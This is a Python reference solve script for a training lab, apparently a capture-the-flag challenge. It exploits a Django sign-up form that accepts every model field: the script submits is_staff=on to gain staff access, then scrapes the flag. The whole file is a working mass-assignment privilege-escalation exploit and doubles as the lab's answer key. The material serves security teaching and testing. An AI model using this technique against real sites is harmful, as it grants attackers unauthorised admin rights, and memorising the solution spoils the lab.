#!/usr/bin/env python3
"""Reference exploit for lab 4 (Sign up).

Usage: python solve.py http://127.0.0.1:<port>

SignUpForm is a ModelForm with fields = "__all__", so it also accepts `is_staff` from the
request. We register with is_staff=on and read the flag in the staff area.
Prints {"main": "FLAG{...}"} and exits 0 on success.
"""
import http.cookiejar
import json
import re
import secrets
import sys
import urllib.parse
import urllib.request


def main():
    if len(sys.argv) != 2:
        sys.exit("usage: solve.py BASE_URL")
    base = sys.argv[1].rstrip("/")

    opener = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar())
    )

    page = opener.open(f"{base}/signup/", timeout=10).read().decode()
    token = re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', page).group(1)
    body = urllib.parse.urlencode({
        "csrfmiddlewaretoken": token,
        "username": f"solver-{secrets.token_hex(4)}",
        "password": secrets.token_urlsafe(16),
        "is_staff": "on",
    }).encode()
    opener.open(f"{base}/signup/", data=body, timeout=10).read()

    response = opener.open(f"{base}/staff/", timeout=10)
    match = re.search(r"FLAG\{[0-9a-f]+\}", response.read().decode())
    if not match:
        sys.exit(f"no flag on {response.geturl()}")
    print(json.dumps({"main": match.group(0)}))


if __name__ == "__main__":
    main()
